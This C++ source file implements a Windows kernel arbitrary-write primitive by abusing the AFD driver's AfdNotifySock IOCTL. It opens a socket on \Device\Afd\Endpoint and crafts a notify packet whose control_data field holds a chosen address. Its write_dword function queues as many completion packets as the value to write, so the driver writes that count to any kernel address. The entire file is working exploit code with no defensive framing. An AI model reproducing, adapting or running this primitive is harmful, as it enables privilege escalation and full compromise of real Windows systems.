#include <impl/include.hxx>
#include <kernel/afd.hxx>

#include <vector>

#include <winsock2.h>
#include <ws2tcpip.h>
#pragma comment(lib, "ws2_32.lib")

namespace
{
	constexpr ULONG  kAfdNotifySock = 0x12127;

	SOCKET g_socket = INVALID_SOCKET;

	/* AFD_NOTIFYSOCK_STRUCT, 0x30 bytes; AfdNotifySock rejects any other
	 * input length and any non-empty output buffer. */
#pragma pack(push, 1)
	struct notify_packet
	{
		HANDLE   completion_port;   // 0x00  must be an IoCompletion object
		void*    list_in;           // 0x08  length_in entries of 0x18
		void*    list_out;           // 0x10  length_out entries of 0x20
		uint64_t control_data;      // 0x18  write target
		uint32_t length_in;         // 0x20  must not be zero
		uint32_t timeout;           // 0x24  -1 disables the wait
		uint32_t length_out;        // 0x28  packets to remove == value written
		uint32_t unknown;           // 0x2C
	};
#pragma pack(pop)

	static_assert( sizeof( notify_packet ) == 0x30, "AFD_NOTIFYSOCK_STRUCT is 0x30 bytes" );
}

namespace afd
{
	bool open( )
	{
		if ( g_socket != INVALID_SOCKET )
			return true;

		WSADATA data{};
		if ( WSAStartup( MAKEWORD( 2, 2 ), &data ) != 0 )
			return false;

		/* A socket handle is an opened file object of \Device\Afd\Endpoint,
		 * which is the device the notify IOCTL dispatches on.  No connection
		 * is required: the dispatch happens before any socket state. */
		g_socket = socket( AF_INET, SOCK_STREAM, IPPROTO_TCP );
		if ( g_socket == INVALID_SOCKET )
		{
			WSACleanup( );
			return false;
		}
		return true;
	}

	void close( )
	{
		if ( g_socket != INVALID_SOCKET )
		{
			closesocket( g_socket );
			g_socket = INVALID_SOCKET;
		}
		WSACleanup( );
	}

	bool write_dword( uint64_t address, uint32_t value )
	{
		if ( g_socket == INVALID_SOCKET || !address )
			return false;

		/* The count that IoRemoveIoCompletion returns is the value written, so
		 * it has to be at least the one packet KeRemoveQueueEx always takes. */
		uint32_t serial = value ? value : minimum_value;

		/* Fresh port per write: a packet left behind by a failed call would
		 * otherwise be counted by the next one. */
		HANDLE port = CreateIoCompletionPort( INVALID_HANDLE_VALUE, nullptr, 0, 0 );
		if ( !port )
			return false;

		bool posted = true;
		for ( uint32_t index = 0; index < serial; ++index )
		{
			if ( !PostQueuedCompletionStatus( port, 0, 0, nullptr ) )
			{
				posted = false;
				break;
			}
		}

		bool written = false;
		if ( posted )
		{
			std::vector< uint8_t > list_in( 0x18, 0 );
			std::vector< uint8_t > list_out( ( size_t)serial * 0x20, 0 );

			notify_packet packet{};
			packet.completion_port = port;
			packet.list_in = list_in.data( );
			packet.list_out = list_out.data( );
			packet.control_data = address;
			packet.length_in = 1;
			packet.timeout = 0xFFFFFFFF;   /* -1: do not wait */
			packet.length_out = serial;
			packet.unknown = 0;

			DWORD returned = 0;
			written = DeviceIoControl( (HANDLE)g_socket, kAfdNotifySock, &packet,
				sizeof( packet ), nullptr, 0, &returned, nullptr ) != FALSE;
		}

		CloseHandle( port );
		return written;
	}
}

